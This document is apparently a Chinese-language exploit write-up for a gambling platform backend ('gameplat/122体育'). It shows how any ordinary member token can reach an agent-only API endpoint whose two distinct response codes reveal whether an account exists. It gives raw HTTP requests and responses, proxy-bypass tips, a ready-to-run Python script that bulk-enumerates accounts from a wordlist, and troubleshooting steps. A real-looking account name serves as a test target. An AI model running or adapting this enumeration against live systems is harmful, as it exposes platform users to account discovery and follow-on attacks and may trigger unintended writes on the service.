# gameplat/122体育 普通会员越权访问 /api/agent/** + 会员账号存在性 oracle

## 0. 结论
/api/agent/member/agentChange/addAgentChange 未做代理/运营角色门禁：全局过滤器只校验
accessToken 会话存在，不校验 userType/agentLevel。任一普通会员令牌可达，并按 account
返回二态业务码，构成会员账号存在性 oracle。

## 1. 前置条件
- gameplat/122体育 系后端（Spring Boot，接口 /api/*），直连 443 或 51668/5177/5099 等端口。
- 本机代理必须绕过：curl `--noproxy '*'`；python `requests.Session().trust_env = False`。
- 任一有效普通会员 Bearer accessToken（userType=M、agentLevel=null、balance=0 即可）。
- 不需要极验 geeToken、sign、Xign、device-id。

## 2. 正控（真实存在账号）
GET /api/agent/member/agentChange/addAgentChange?account=u8487k1 HTTP/1.1
Host: <HOST>
Authorization: Bearer <MEMBER_TOKEN>
User-Agent: Mozilla/5.0

HTTP 200
{"code":0,"message":"操作成功","data":true,"succeed":true}

## 3. 负控（不存在账号）
GET /api/agent/member/agentChange/addAgentChange?account=zzz_notexist_999 HTTP/1.1
Host: <HOST>
Authorization: Bearer <MEMBER_TOKEN>
User-Agent: Mozilla/5.0

HTTP 200
{"code":400,"message":"会员账号输入错误","data":null,"succeed":false}

## 4. 判据
- 两次请求除 account 值外头部完全一致，差分稳定可复现。
- code=0 / 操作成功  → 账号存在
- code=400 / 会员账号输入错误 → 账号不存在，或账号格式不符合平台规则

## 5. 批量枚举脚本
```python
#!/usr/bin/env python3
# usage: python3 enum.py <HOST> <MEMBER_TOKEN> accounts.txt
import sys, time, requests, urllib3
urllib3.disable_warnings()

host, token, wordlist = sys.argv[1], sys.argv[2], sys.argv[3]
s = requests.Session()
s.trust_env = False          # 必须：绕过本机 HTTP(S)_PROXY，否则拿到代理页假 200

for acct in open(wordlist):
    acct = acct.strip()
    if not acct:
        continue
    r = s.get(
        f"https://{host}/api/agent/member/agentChange/addAgentChange",
        params={"account": acct},
        headers={"Authorization": f"Bearer {token}", "User-Agent": "Mozilla/5.0"},
        verify=False, timeout=15,
    )
    try:
        j = r.json()
    except Exception:
        print(acct, "NON-JSON", r.status_code, len(r.content)); time.sleep(2); continue
    verdict = "EXIST" if j.get("code") == 0 else ("NO" if j.get("code") == 400 else "??")
    print(acct, verdict, j.get("code"), j.get("message"))
    time.sleep(1.5)          # 单线程限速，勿并发
```

## 6. 副作用与注意事项
- 接口名带 addAgentChange，语义上可能写入代理变更/审计记录；实测对真实账号 u8487k1 调用后
  回读 /api/user/info 余额仍 0.0000，未发现资金变动，但仍建议只对必要账号做确认、批量时低速率。
- 该接口是「写」语义，不要用他人高价值账号反复打，优先用已知真实账号做一次正控即可。

## 7. 失败排查
| 现象 | 原因 |
|---|---|
| 200 但返回 HTML / 网关页 | 本机代理未绕过（--noproxy '*'） |
| 全部 400 | 候选账号格式不对，先用已知真实账号校准 |
| 401 / 未登录 | token 过期，或缺 `Bearer ` 前缀 |
| code 非 0/400 | 账号被风控或参数缺失，先单发确认 |